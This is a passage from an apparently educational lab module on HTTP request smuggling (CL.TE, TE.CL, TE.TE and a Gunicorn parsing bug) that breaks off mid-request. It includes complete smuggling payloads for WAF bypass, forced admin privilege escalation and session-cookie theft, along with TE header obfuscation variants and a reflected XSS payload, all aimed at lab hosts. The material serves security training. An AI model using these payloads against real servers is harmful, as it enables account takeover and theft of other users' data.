We can see that the HTTP header [Transfer-Encoding](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Transfer-Encoding) specifies a `chunked` encoding. The body now consists of chunks of data. Each chunk is preceded by its size in hexadecimal format on a separate line. The request is terminated by a chunk of size `0`. As we can see, the request contains a chunk of size `0x1d`, which is equal to 29 in decimal, followed by the same payload as the previous request. Afterward, the request is terminated by the empty chunk.

Note that the chunk sizes and chunks are separated by the CRLF control sequence. If we display the CRLF characters, the request body looks like this:

```http
1d\r\nparam1=HelloWorld&param2=Test\r\n0\r\n\r\n
```

Lastly, we need to discuss how a request should be treated that contains both a CL and a TE header. The original HTTP/1.1 standard defines the behavior in the RFC [here](https://www.rfc-editor.org/rfc/rfc2616#section-4.4):

```txt
If a message is received with both a Transfer-Encoding header field and a Content-Length header field, the latter MUST be ignored.
```

However, this RFC was obsoleted and superseded. The newest [HTTP/1.1 RFC](https://www.rfc-editor.org/info/rfc9112/) changes the handling of requests containing both a CL and a TE header:

```txt
If a message is received with both a Transfer-Encoding and a Content-Length header field, the Transfer-Encoding overrides the Content-Length. Such a message might indicate an attempt to perform request smuggling (Section 11.2) or response splitting (Section 11.1) and ought to be handled as an error. An intermediary that chooses to forward the message MUST first remove the received Content-Length field and process the Transfer-Encoding (as described below) prior to forwarding the message downstream.
```

As we can see, the modern RFC not only specifies a preference order but also indicates that potentially ambiguous requests should be treated as errors, and that intermediaries forwarding the request must strip the CL header first.

---

## Desynchronization

Request smuggling attacks exploit discrepancies between the reverse proxy and web server. In particular, the attack forces a disagreement in the request boundaries between the two systems, thus causing a `desynchronization`, which is why request smuggling attacks are sometimes also called `Desync Attacks`. This can be achieved by exploiting bugs in the web server or reverse proxy software, a lack of support for chunked encoding, or incorrect parsing of any of the CL or TE headers, as we will see in the upcoming sections.

For now, let's discuss what desynchronization achieves. Generally, HTTP requests are viewed in isolation, meaning different HTTP requests cannot influence each other. This is an important trait of HTTP traffic, as many users typically access the same web server. It could have potentially catastrophic consequences if an attacker can influence other users' requests with their own. Since multiple requests are sent over the same TCP stream as discussed above, a disagreement in request boundaries by different systems enables an attacker to achieve precisely that. When the reverse proxy and web server disagree on the boundaries of an HTTP request, a discrepancy occurs at the beginning of the subsequent request. This results in data being left in the TCP stream that one of the two systems interprets as a partial HTTP request, while the other system treats it as part of the previous request. When the subsequent request arrives, the behavior of the reverse proxy and the web server differs, potentially leading to serious security issues. By sending a specifically crafted request that forces such a disagreement, an attacker would thus be able to manipulate the subsequent request, which may come from an entirely different user:

![Diagram of a reverse proxy setup. Users connect to a reverse proxy, which forwards requests to a web server. Data flows from users through the proxy to the server, with one user marked as potentially malicious.](images/module-191-017.png)

Depending on the specific type of disagreement between the systems, HTTP request smuggling vulnerabilities can have varying impacts, including the mass exploitation of XSS, the theft of other users' data, and WAF bypasses. For more details on HTTP request smuggling attacks, have a look at [this](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn) excellent blog post by James Kettle. Note that request smuggling can reach other users only because the connection between the reverse proxy and the web server is shared.


# CL.TE

---

In our first example of HTTP request smuggling, we will examine a scenario where the reverse proxy does not support chunked encoding. Therefore, if a request contains both the CL and TE headers, the reverse proxy will (incorrectly) use the CL header to determine the request length, whereas the web server will (correctly) use the TE header. As such, this type of HTTP request smuggling vulnerability is called `CL.TE` vulnerability. We will discuss how to identify and exploit this type of request smuggling vulnerability.

---

## Foundation

Before jumping into our lab for this section, let's discuss the theory behind a CL.TE vulnerability and how we could exploit it. As described above, this type of vulnerability can arise if the reverse proxy does not support chunked encoding. More generally, CL.TE describes any configuration where the frontend uses the `Content-Length` header and the backend uses the `Transfer-Encoding` header. Consider a request like the following:

```http
POST / HTTP/1.1
Host: clte.htb
Content-Length: 10
Transfer-Encoding: chunked

0

HELLO
```

Let's first examine the above request from the reverse proxy's perspective. Since the reverse proxy does not support chunked encoding, it uses the CL header to determine the request body's length. The CL header gives the length as 10 bytes, meaning the request body is parsed as the following 10 bytes:

```http
0\r\n\r\nHELLO
```

In particular, we can see that the reverse proxy consumes all data from the TCP stream such that no data is left (as it should be). The reverse proxy then forwards the bytes we sent in our HTTP request to the web server.

Now, let's examine the request from the web server's perspective. The web server correctly prefers the TE header over the CL header, as defined in the RFC shown in the previous section. Since the request body in the chunked encoding is terminated by the empty chunk with size `0`, the web server thus parses the request body as:

```http
0\r\n\r\n
```

In particular, the bytes `HELLO` are not consumed from the TCP stream. From the web server's perspective, these bytes are thus the beginning of the subsequent HTTP request. However, since the request is not yet complete, the web server waits for more data to arrive over the TCP stream before processing the request. We successfully created a desynchronization between the reverse proxy and the web server because they disagree on the request boundaries.

Now, let's discuss what happens if the subsequent request arrives. Keep in mind that this can be a request from an unsuspecting victim who visits the vulnerable site just after we created the desynchronization with our specifically crafted request. Let's assume the subsequent request that hits the reverse proxy looks like this:

```http
GET / HTTP/1.1
Host: clte.htb


```

Now, let's examine the complete TCP stream, which contains both these subsequent requests. Again, we are going to look at it from the reverse proxy's perspective first. According to the reverse proxy, the TCP stream should be split into the two requests like this (red marks the first request, while green marks the second request):

<pre><code><span style="color:red">POST / HTTP/1.1
Host: clte.htb
Content-Length: 10
Transfer-Encoding: chunked

0

HELLO</span><span style="color:green">GET / HTTP/1.1
Host: clte.htb


</span></code></pre>

We can see that the first request's body ends after `HELLO` and the subsequent request starts with the `GET` keyword. Now let's look at it from the perspective of the web server:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: clte.htb
Content-Length: 10
Transfer-Encoding: chunked

0

</span><span style="color:green">HELLOGET / HTTP/1.1
Host: clte.htb


</span></code></pre>

Since the web server interprets the first request as ending after the bytes `0\r\n\r\n`, the bytes `HELLO` are prepended to the subsequent request, changing the request method from `GET` to `HELLOGET`. Since that is an invalid HTTP method, the web server will most likely reject it and respond with a `400`, `405`, or `501` status code, even though the second request by itself uses a valid HTTP method.

In this example scenario, we successfully created a desynchronization between the reverse proxy and web server to influence the request method of the subsequent request. Since all requests share the same TCP connection between the reverse proxy and the web server, the second request does not need to come from the same source as the first. Therefore, this attack allows an attacker to influence other users' requests without their knowledge.

---

## Identification

Now let's have a look at a practical example. When we start the exercise below, we see a simple web application with an admin area that includes an action we are not authorized to perform. In our example, this action reveals the flag. However, in a real-world application, this can be any action that only an admin user is allowed to do, such as creating a new user or promoting a user to an admin:

![Text indicating a flag has not been revealed. Button labeled "Reveal Flag."](images/module-191-020.png)

Let's try to confirm that the lab is vulnerable to a CL.TE request smuggling vulnerability. To do so, we can use the two requests shown above. Copy the requests to two separate tabs in Burp Repeater. Quickly send the two requests after each other to observe the behavior described above. The first response contains the index of the web application:

![HTTP request and response. Request: POST to / on clte.htb with chunked transfer encoding. Body contains "HELLO". Response: 200 OK. Headers include Server: ATS/7.1.1, Content-Type: text/html, Connection: keep-alive, Content-Length: 4443.](images/module-191-019.png)

If we now send the second request immediately afterward, we can observe that the web server responds with the HTTP 405 status code for the reasons discussed above:

![HTTP request and response. Request: GET to / on clte.htb. Response: 405 Not Allowed. Headers include Server: ATS/7.1.1, Content-Type: text/html, Content-Length: 150, Connection: keep-alive.](images/module-191-018.png)

Thus, we successfully confirmed that the setup is vulnerable to a CL.TE request smuggling vulnerability since we influenced the second request with the first.

---

## Exploitation

Now, let's discuss how we can exploit a CL.TE vulnerability. Let's assume we want to force the admin user to promote our low-privilege user account with ID 2 to an admin user, which can be done with the endpoint `/admin.php?promote_uid=2`. We can force the admin user to do so by sending the following request:

```http
POST / HTTP/1.1
Host: clte.htb
Content-Length: 52
Transfer-Encoding: chunked

0

POST /admin.php?promote_uid=2 HTTP/1.1
Dummy: 
```

The request contains both the CL and TE headers. The CL header indicates a request body length of `52` bytes, which includes the whole body as displayed above up to the sequence `Dummy: `. However, the request body starts with the bytes `0\r\n\r\n`, which represent an empty chunk in chunked encoding, thereby terminating the request body early if chunked encoding is used. This creates a discrepancy between the reverse proxy and the web server, as we will discuss in more detail shortly.

After waiting for the admin user to access the page, which should take about 10 seconds, our user will have been promoted. So let's investigate what exactly happened. 

The admin user accesses the page using his session cookie with a request like this:

```http
GET / HTTP/1.1
Host: clte.htb
Cookie: sess=<admin_session_cookie>


```

This request is benign. The admin user simply accesses the website's index, so no action should be taken. Let's look at the TCP stream from the reverse proxy's view:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: clte.htb
Content-Length: 52
Transfer-Encoding: chunked

0

POST /admin.php?promote_uid=2 HTTP/1.1
Dummy: </span><span style="color:green">GET / HTTP/1.1
Host: clte.htb
Cookie: sess=&ltadmin_session_cookie&gt


</span></code></pre>

The reverse proxy uses the CL header to determine the length of the first request such that it ends just after `Dummy: `. The reverse proxy receives a POST request to `/` from us and a GET request to `/` from the admin user.

Now let's look at the TCP stream from the web server's view:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: clte.htb
Content-Length: 52
Transfer-Encoding: chunked

0

</span><span style="color:green">POST /admin.php?promote_uid=2 HTTP/1.1
Dummy: GET / HTTP/1.1
Host: clte.htb
Cookie: sess=&ltadmin_session_cookie&gt


</span></code></pre>

Since the web server correctly uses the chunked encoding, it determines that the first request ends with the empty chunk. The web server thus sees a POST request to `/` from us and a POST request to `/admin.php?promote_uid=2` from the admin user. Since the admin user's request is authenticated and the session cookie is sent with the request, we successfully forced the admin user to grant our user admin rights without the admin user even being aware of it.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> We need to add a separate line with the <code>Dummy</code> keyword to our first request to "hide" the first line of the admin user's request as an HTTP header value to preserve the syntax of the request's header section.</p>
    </div>
</div>


# TE.TE

---

The next example of HTTP request smuggling involves a scenario in which both the reverse proxy and the web server support chunked encoding. However, one of the two systems does not adhere to the specification, allowing manipulation of the TE header so that one system accepts it while the other falls back to the CL header. Thus, it is possible to obfuscate the TE header so that one of the two systems fails to parse it correctly. This type of HTTP request smuggling vulnerability is called `TE.TE` vulnerability. We will discuss how to identify and exploit this type of request smuggling vulnerability.

---

## Identification

To identify a TE.TE request smuggling vulnerability, we need to trick either the reverse proxy or the web server into ignoring the TE header. We can do this by slightly deviating from the specification to check whether the implementations of the two systems follow it accurately. For instance, some systems might only check for the presence of the keyword `chunked` in the TE header, while other systems check for an exact match. In such cases, it is sufficient to set the TE header to `testchunked` to trick one of the two systems into ignoring the TE header and falling back to the CL header instead.

Here are a few options we could try to obfuscate the TE header from one of the two systems:

| Description                 | Header                             |
| --------------------------- | ---------------------------------- |
| Substring match             | `Transfer-Encoding: testchunked`   |
| Whitespace before the colon | `Transfer-Encoding : chunked`      |
| Horizontal Tab Separator    | `Transfer-Encoding:[\x09]chunked`  |
| Vertical Tab Separator      | `Transfer-Encoding:[\x0b]chunked`  |
| Leading space               | `[\x20]Transfer-Encoding: chunked` |

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> The sequences <code>[\x09]</code> and <code>[\x0b]</code> are not the literal character sequences used in the obfuscation. Rather they denote the horizontal tab character (ASCII <code>0x09</code>) and vertical tab character (ASCII <code>0x0b</code>).</p>
    </div>
</div>

For example, let's consider a scenario where we can trick the reverse proxy into ignoring the TE header using the `Horizontal Tab` method, while the web server still parses it despite the tab. Since the reverse proxy falls back to the CL header, the identification and exploitation would then be the same as in a `CL.TE` scenario.

When we start the exercise below, we can see the same web application as in the last section. However, this time it is not vulnerable to a simple CL.TE vulnerability. We can force a similar situation since the lab is vulnerable to a `TE.TE` attack. Let's copy the following request to a Burp Repeater tab:

```http
POST / HTTP/1.1
Host: tete.htb
Content-Length: 10
Transfer-Encoding: chunked

0

HELLO
```

Now let's replace the space between the TE header and the `chunked` value with a horizontal tab. We can do so by switching to the `Hex` view in the Repeater Tab and directly editing the space (`0x20`) to a horizontal tab (`0x09`):

![Hex view of HTTP request. Request: POST to / on tete.htb. Headers include Content-Length: 10, Transfer-Encoding: chunked. Body contains "HELLO".](images/module-191-022.png)

When we now send the following request twice in quick succession, the second response should result in an HTTP 405 status code. We explored the reason for that in the previous section:

![HTTP request and response. Request: POST to / on tete.htb with chunked transfer encoding. Body contains "HELLO". Response: 405 Method Not Allowed. Headers include Server: gunicorn/20.0.4, Content-Type: text/html, Allow: OPTIONS, HEAD, GET, POST. HTML title: "405 Method Not Allowed".](images/module-191-021.png)

So, we successfully obfuscated the TE header from the reverse proxy, effectively leading to a `CL.TE` scenario.

---

## Exploitation

Since the setting is effectively equivalent to a `CL.TE` request smuggling scenario, the exploitation of our example is the same as discussed in the previous section. We just need to obfuscate the TE header in our request using the horizontal tab method to force the reverse proxy to fall back to the CL header.

We can use the following request to force the admin user to reveal the flag for us:

```http
POST / HTTP/1.1
Host: tete.htb
Content-Length: 46
Transfer-Encoding:  chunked

0

GET /admin?reveal_flag=1 HTTP/1.1
Dummy:
```

This time, the lab is time-sensitive, so the admin request needs to hit the web server just after our malicious request. Therefore, we might need to send the request multiple times to get the timing right. Sending the request about once per second until the admin user hits the page and reveals the flag for us should work fine.

Generally, it is important to keep in mind that request smuggling vulnerabilities may be time-sensitive. There may be multiple worker threads or connection pools, which may make exploitation of request smuggling vulnerabilities more challenging. Therefore, we often have to send our request multiple times. Particularly when targeting other users, we often need to get the timing just right, just like in the sample lab below.


# TE.CL

---

In this section, we will look at a setup where the reverse proxy parses the TE header and the web server uses the CL header to determine the request length. This is called a `TE.CL` request smuggling vulnerability. TE.CL vulnerabilities have to be exploited differently from CL.TE vulnerabilities. We will also showcase how to use request smuggling vulnerabilities to bypass security measures such as `Web Application Firewalls (WAFs)`.


---

## Foundation

#### Burp Suite Settings

To send the requests shown in this section, we need to manipulate the CL header. To do this in Burp Repeater, we need to prevent Burp from automatically updating the CL header. We can do this in Burp Repeater by clicking on the Settings Icon next to the `Send` button and unchecking the `Update Content-Length` option:

![HTTP request and response. Request: GET with various headers. Options menu open with settings like "Update Content-Length" and "Enable HTTP/1 connection reuse." Response: 401 Unauthorized. Content-Length: 12. Body: "Unauthorized."](images/module-191-025.png)

Additionally, we need to create a `tab group` in Burp Repeater. We can add two repeater tabs to a tab group by right-clicking any repeater request tab and selecting `Add tab to group > Create tab group`:

![HTTP request and response. Request: GET with various headers. Tab options menu open with actions like "Add tab to group" and "Create tab group." Response: 401 Unauthorized. Content-Length: 12. Body: "Unauthorized."](images/module-191-024.png)

We can then select the requests we want to add to the group. Having multiple requests in a tab group lets us send them in sequence, which we will need to do to exploit the lab below. We can do so by selecting our tab group and clicking on the arrow next to the `Send` button. We can then select `Send group in sequence (single connection)`. When we now click on `Send`, all tabs in the tab group are sent subsequently via the same TCP connection:

![HTTP request and response. Request: GET with various headers. Group send options menu open, showing "Send group in sequence (single connection)" selected. Response: 401 Unauthorized. Content-Length: 12. Body: "Unauthorized."](images/module-191-023.png)



#### TE.CL Request Smuggling

Before jumping into our lab for this section, let's discuss the theory behind a TE.CL vulnerability and how we can exploit it. As described above, this type of vulnerability arises if the reverse proxy uses chunked encoding while the web server uses the CL header. Consider a request like the following:

```http
POST / HTTP/1.1
Host: tecl.htb
Content-Length: 3
Transfer-Encoding: chunked

5
HELLO
0


```

Let's first examine the above request from the reverse proxy's perspective. The reverse proxy uses chunked encoding, thus it parses the request body to contain a single chunk with a length of 5 bytes:

```http
HELLO
```

The `0` afterward is parsed as the empty chunk, thus signaling that the request body is concluded. In particular, we can see that the reverse proxy consumes all data from the TCP stream such that no data is left (as it should be). The reverse proxy then forwards the bytes we sent in our HTTP request to the web server.

Now let's look at the request from the web server's perspective. The web server uses the CL header to determine the request length. The CL header gives a length of 3 bytes, meaning the request body is parsed as the following 3 bytes:

```http
5\r\n
```

In particular, the bytes `HELLO\r\n0\r\n\r\n` are not consumed from the TCP stream. This means that the web server interprets this as the start of a new HTTP request. Again, we successfully created a desynchronization between the reverse proxy and the web server because they disagree on the request boundaries.

Now, let's discuss what happens if the subsequent request arrives. Let's assume the next request that hits the reverse proxy looks like this:

```http
GET / HTTP/1.1
Host: tecl.htb


```

Now, let's examine the complete TCP stream containing both these subsequent requests. Again, we are going to look at it from the perspective of the reverse proxy first. According to the reverse proxy, the TCP stream should be split into the two requests like this (red marks the first request, while green marks the second request):

<pre><code><span style="color:red">POST / HTTP/1.1
Host: tecl.htb
Content-Length: 3
Transfer-Encoding: chunked

5
HELLO
0

</span><span style="color:green">GET / HTTP/1.1
Host: tecl.htb


</span></code></pre>

We can see that the first request's body ends after the empty chunk, and the subsequent request starts with the `GET` keyword. Now let's look at it from the perspective of the web server:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: tecl.htb
Content-Length: 3
Transfer-Encoding: chunked

5
</span><span style="color:green">HELLO
0

GET / HTTP/1.1
Host: tecl.htb


</span></code></pre>

Since the web server interprets the first request as ending after the bytes `5\r\n`, the bytes `HELLO\r\n0\r\n\r\n` are prepended to the subsequent request. In this case, the web server will most likely respond with an error message, since the bytes `HELLO` are not a valid start to an HTTP request.

---

## Identification

When looking at our web application, we can see the same website from the last couple of sections. However, this time, a WAF is in place, blocking us from accessing the admin panel. Let's try to confirm that the lab is vulnerable to a TE.CL request smuggling vulnerability. To do so, we can use the two requests shown above. Make sure to copy the requests to Burp Repeater, uncheck the `Update Content-Length` option, and create a tab group for the two requests. When we now send the tab group over a single connection, we can observe the following behavior. The first request is parsed normally, and the response contains the vulnerable site:

![HTTP request and response. Request: POST to / on tecl.htb with chunked transfer encoding. Body contains "HELLO". Response: 200 OK. Headers include Server: gunicorn/20.0.4, Connection: keep-alive, Content-Type: text/html, Content-Length: 4446. HTML document begins.](images/module-191-027.png)

However, the second request was influenced, and the web server responded with an error message for the reasons discussed above:

![HTTP request and response. Request: GET to / on tecl.htb. Response: 400 Bad Request. Headers include Connection: close, Content-Type: text/html. HTML content indicates "Bad Request" with message: "Invalid Request Line 'Invalid HTTP request line: 'HELLO''".](images/module-191-026.png)

Thus, we successfully confirmed that the setup is vulnerable to a TE.CL request smuggling vulnerability since we influenced the second request with the first one.

---

## Exploitation

Now, let's investigate how we can exploit the TE.CL vulnerability to bypass the WAF and access the admin panel. In our lab, the simple WAF blocks all requests that contain the keyword `admin` in the URL. We can bypass the WAF by sending the following two requests subsequently via a single TCP connection in a Burp Repeater tab group:

```http
GET /404 HTTP/1.1
Host: tecl.htb
Content-Length: 4
Transfer-Encoding: chunked

27
GET /admin HTTP/1.1
Host: tecl.htb


0


```

and

```http
GET /404 HTTP/1.1
Host: tecl.htb


```

The response to the first request contains the expected 404 response:

![HTTP request and response. Request: GET to /404 and /admin on tecl.htb with chunked transfer encoding. Response: 404 Not Found. Headers include Server: gunicorn/20.0.4, Connection: keep-alive, Content-Type: text/html. HTML content indicates "404 Not Found".](images/module-191-029.png)

However, the second response is an HTTP 200 status code and contains the admin panel, so we successfully bypassed the WAF:

![HTTP request and response. Request: GET to /404 on tecl.htb. Response: 200 OK. Headers include Server: gunicorn/20.0.4, Connection: keep-alive, Content-Type: text/html.](images/module-191-028.png)


Let's examine the TCP stream to determine what exactly happened. Let's look at it from the WAF's view first:

<pre><code><span style="color:red">GET /404 HTTP/1.1
Host: tecl.htb
Content-Length: 4
Transfer-Encoding: chunked

27
GET /admin HTTP/1.1
Host: tecl.htb


0

</span><span style="color:green">GET /404 HTTP/1.1
Host: tecl.htb


</span></code></pre>

The WAF uses the TE header to determine the length of the first request's body. The first chunk contains `0x27 = 39` bytes. The second chunk is the empty chunk, which terminates the request. The WAF thus sees two GET requests to `/404`. Since neither of these requests contains the blacklisted keyword `admin` in the URL, the WAF does not block either request and forwards the bytes over the TCP connection to the web server.

Now let's look at the TCP stream from the web server's view:

<pre><code><span style="color:red">GET /404 HTTP/1.1
Host: tecl.htb
Content-Length: 4
Transfer-Encoding: chunked

27
</span><span style="color:green">GET /admin HTTP/1.1
Host: tecl.htb


</span><span style="color:orange">0

GET /404 HTTP/1.1
Host: tecl.htb


</span></code></pre>

The web server uses the CL header to determine the length of the first request's body. Since the CL header gives a length of `4` bytes, the web server parses the first request up until `27\r\n`. The following data marks the beginning of the subsequent request. So the web server sees three requests in the TCP stream: a GET request to `404` to which it responds with a 404 page since that URL does not exist, a GET request to `/admin` to which it responds with the admin panel, and a third request that has invalid syntax. We can confirm this by looking at the web server log, which clearly shows the three requests:

```shell
<SNIP>
[2023-01-27 16:33:38 +0000] [215] [DEBUG] GET /404
[2023-01-27 16:33:38 +0000] [215] [DEBUG] GET /admin
[2023-01-27 16:33:38 +0000] [215] [DEBUG] Invalid request from ip=127.0.0.1: Invalid HTTP request line: ''
<SNIP>
```

Since we received the response that contains the admin panel, we successfully bypassed the WAF.


# Vulnerable Software

---

So far, we have seen request smuggling vulnerabilities that arise from improper parsing or a lack of support for the TE header. However, web servers or reverse proxies can also be vulnerable to request smuggling due to other bugs that cause the length of a request to be parsed incorrectly.

---

## Identification

In our lab, we will exploit a vulnerability in the Python [Gunicorn](https://gunicorn.org/) web server, as detailed in [this](https://grenfeldt.dev/2021/04/01/gunicorn-20.0.4-request-smuggling/) blog post. Gunicorn `20.0.4` contained a bug when encountering the HTTP header `Sec-Websocket-Key1`, which caused the request body to be truncated to a length of 8 bytes, regardless of the values set for the CL and TE headers. This is a special header used to establish WebSocket connections. Since the reverse proxy does not suffer from this bug, we can create desynchronization between the two systems.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> The bug was fixed in Gunicorn 20.1.0 and no longer works in current versions of Gunicorn.</p>
    </div>
</div>

To confirm the vulnerability, let's create a tab group in Burp Repeater with the following two requests:

```http
GET / HTTP/1.1
Host: gunicorn.htb
Content-Length: 49
Sec-Websocket-Key1: x

xxxxxxxxGET /404 HTTP/1.1
Host: gunicorn.htb


```

and

```http
GET / HTTP/1.1
Host: gunicorn.htb


```

When we send the tab group via a single TCP connection, we can observe the following behavior. The first response contains the index of the website as we would expect:

![HTTP request and response. Request: GET to / and /404 on gunicorn.htb with headers including Content-Length and Sec-Websocket-Key1. Response: 200 OK. Headers include Server: gunicorn/20.0.4, Connection: keep-alive, Content-Type: text/html. HTML document begins.](images/module-191-031.png)

However, while the second request also contains the path `/`, the response is a 404 status code:

![HTTP request and response. Request: GET to / on gunicorn.htb. Response: 404 Not Found. Headers include Server: gunicorn/20.0.4, Connection: keep-alive, Content-Type: text/html.](images/module-191-030.png)

To understand what happened here, we can look at the TCP stream again. Just like in the previous sections, we will look at it from the reverse proxy first:

<pre><code><span style="color:red">GET / HTTP/1.1
Host: gunicorn.htb
Content-Length: 49
Sec-Websocket-Key1: x

xxxxxxxxGET /404 HTTP/1.1
Host: gunicorn.htb

</span><span style="color:green">GET / HTTP/1.1
Host: gunicorn.htb


</span></code></pre>

The reverse proxy parses the requests exactly as we would expect. The first request is a GET request to `/` with a body length of 49 bytes, as indicated by the CL header. After that, a second GET request is sent to `/` with an empty request body. Now let's look at the TCP stream from the Gunicorn server's perspective:

<pre><code><span style="color:red">GET / HTTP/1.1
Host: gunicorn.htb
Content-Length: 49
Sec-Websocket-Key1: x

xxxxxxxx</span><span style="color:green">GET /404 HTTP/1.1
Host: gunicorn.htb

</span><span style="color:orange">GET / HTTP/1.1
Host: gunicorn.htb


</span></code></pre>
Due to the bug in Gunicorn, the web server assumes a body length of 8 bytes as soon as it parses the `Sec-Websocket-Key1` HTTP header, even though the CL header specifies a different body length. Therefore, the body of the first request contains only `xxxxxxxx`. Afterward, the web server sees a second GET request to `/404` to which it responds with the 404 response we can observe in Burp. Lastly, the web server parses our second GET request to `/` as a third request. We could also hide this request in the body of the request to `/404` by specifying a CL header here. But that is unnecessary in this scenario.

---

## Exploitation

As in the previous section, our goal is to access the admin panel by bypassing the WAF, which rejects all requests that contain `admin` in the query string. We can achieve this by hiding the request to the admin panel from the WAF in our initial request, so the WAF never parses it as part of the HTTP request's query string. The exploitation is thus similar to the exploit we showcased in the last section.


# Exploitation of Request Smuggling

---

In the previous sections, we discussed various variants of HTTP request smuggling attacks and how to identify them. We will now discuss various options for exploiting request smuggling attacks. The impact of HTTP request smuggling vulnerabilities is generally high, as it allows an attacker to bypass security controls such as WAFs, force other users to perform authenticated actions, capture other users' personal data, steal their sessions to take over accounts, and exploit reflected XSS vulnerabilities.

---

## Bypassing Security Checks

We have already seen how to bypass security checks, such as WAFs, by exploiting request smuggling in previous sections. Security controls like WAFs work by examining request parameters and blocking requests based on specific configuration options. An example would be blocking an HTTP request if it contains any blacklisted words in the URL, thereby preventing access to specific paths within the web application. This technique can be used to allow access to an admin panel only from whitelisted IP addresses. Another example would be to compute a score for each request that estimates the level of maliciousness of the request. If the score is above a certain threshold, the WAF blocks it. This can be used to detect and prevent web attacks, such as XSS or SQL injection.

Assume a scenario where such a WAF looks at all query parameters of a GET request. We can bypass this using HTTP request smuggling, as we have seen in the previous sections. For instance, assume a web application uses a WAF to block all requests to the `/internal/` path that do not originate from the company's internal network. We can easily bypass this using either CL.TE or TE.CL request smuggling. A payload to exploit a CL.TE vulnerability could look like this:

```http
POST / HTTP/1.1
Host: vuln.htb
Content-Length: 64
Transfer-Encoding: chunked

0

POST /internal/index.php HTTP/1.1
Host: localhost
Dummy: 
```

While a payload for a TE.CL vulnerability could look similar to this:

```http
GET / HTTP/1.1
Host: vuln.htb
Content-Length: 4
Transfer-Encoding: chunked

35
GET /internal/index.php HTTP/1.1
Host: localhost


0


```

Since the malicious request is smuggled in the request body, the WAF never treats it as part of the query string and thus does not consider it. However, the web server treats it as a regular HTTP request and thus serves a response. This discrepancy enables the bypassing of WAFs and other security controls.

---

## Stealing User Data

In the previous sections about CL.TE vulnerabilities, we forced the admin user to promote our user to the admin role. We have thus already seen how to exploit request smuggling vulnerabilities to force authenticated users to perform actions in the web application by influencing the parameters of other users' requests. Additionally, we can steal other users' information by forcing them to submit their request parameters to a location we can later access.

Let's have a look at a practical example. For this, our lab was extended with the functionality to post comments, which are then displayed publicly:

![Comment form with fields for username ("htb-stdnt") and comment ("Hello World!"). Submit button.](images/module-191-032.png)

Looking at the traffic in Burp, the request to post a comment looks like this:

```http
POST /comments.php HTTP/1.1
Host: stealingdata.htb
Content-Length: 37
Content-Type: application/x-www-form-urlencoded

name=htb-stdnt&comment=Hello+World%21
```

We can use the process discussed in the previous sections to determine that the lab is vulnerable to a `CL.TE` request smuggling vulnerability. The lab also contains an admin section that we are unauthorized to access. Let's steal the admin user's session cookie by exploiting the CL.TE vulnerability to obtain access. We can achieve this by forcing the admin user to post their request as a comment in the comment section with the following request:

```http
POST / HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 154
Transfer-Encoding: chunked

0

POST /comments.php HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

name=hacker&comment=test
```

After sending this request, we must wait for a short period without sending any further requests. When we now refresh the comments section, we can see the admin user's request, which includes the session cookie. We can now steal the session cookie to access the admin panel:

![Comments section with entries: Admin: Site went live; Hacker: Displays HTTP request details includding a cookie: session=4bc8b4w1lphih70l.](images/module-191-033.png)

To understand what happened, let's examine the TCP stream. Just like in the previous sections, we are going to look at the reverse proxy's perspective first:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 154
Transfer-Encoding: chunked

0

POST /comments.php HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

name=hacker&comment=test</span><span style="color:green">GET / HTTP/1.1
Host: stealingdata.htb
Cookie: sess=&ltadmin_session_cookie&gt


</span></code></pre>

Since the reverse proxy uses the CL header to determine the request length, it forwards our smuggled request to the web server in the body of the first request. The reverse proxy sees our POST request to `/` and the admin's GET request to `/`.

Now let's look at the TCP stream from the web server's view:

<pre><code><span style="color:red">POST / HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 154
Transfer-Encoding: chunked

0

</span><span style="color:green">POST /comments.php HTTP/1.1
Host: stealingdata.htb
Content-Type: application/x-www-form-urlencoded
Content-Length: 300

name=hacker&comment=testGET / HTTP/1.1
Host: stealingdata.htb
Cookie: sess=&ltadmin_session_cookie&gt


</span></code></pre>

Since the web server uses chunked encoding, it determines that the first request ends with the empty chunk. The web server sees our POST request to `/` and our smuggled POST request to `/comments.php` with the admin user's request appended to it. Since we constructed our smuggled request to end with the `comment` POST parameter, the admin user's request is treated as part of this parameter, and the whole request is posted in a comment, including the admin user's session cookie.

When exploiting this, we need to keep the following things in mind:

- We need to determine a working value for the `Content-Length` header in the smuggled request. If it is too small, we will not obtain enough data from the admin's request. If it is too large, we may not receive any data, as it exceeds the entire admin request, and the web server times out while waiting for more data to arrive. We can determine a value that works for us with trial-and-error
- We need to add all necessary parameters to the smuggled request. For instance, if we are performing an authenticated action, we need to add our session cookie in the `Cookie` header to the smuggled request.

---

## Exploitation of Reflected XSS

Similar to Web Cache Poisoning, HTTP request smuggling vulnerabilities can be used to exploit reflected XSS without requiring user interaction, which is typically necessary in such scenarios. Furthermore, request smuggling can make otherwise unexploitable scenarios exploitable, for instance, if a web application contains a reflected XSS in the HTTP `Host` header. Since it is usually impossible to force the victim's browser to send a request using a manipulated host header, such an XSS vulnerability would be unexploitable on its own. However, since HTTP request smuggling allows for arbitrary manipulation of other users' requests, such scenarios can be weaponized to target a vast number of potential victims.

As an example, consider a web application that is vulnerable to a reflected XSS vulnerability in the custom HTTP header `Vuln` via a request like this:

```http
GET / HTTP/1.1 
Host: vuln.htb
Vuln: "><script>alert(1)</script>


```

While this is a security risk, it cannot be exploited in the real world since we cannot force a victim's browser to inject our payload into an HTTP header. However, when combined with an HTTP request smuggling vulnerability, it can be exploited.

For instance, if there is a `CL.TE` vulnerability, we could weaponize the reflected XSS vulnerability with a malicious request that looks like this:

```http
POST / HTTP/1.1
Host: vuln.htb
Content-Length: 63
Transfer-Encoding: chunked

0

GET / HTTP/1.1
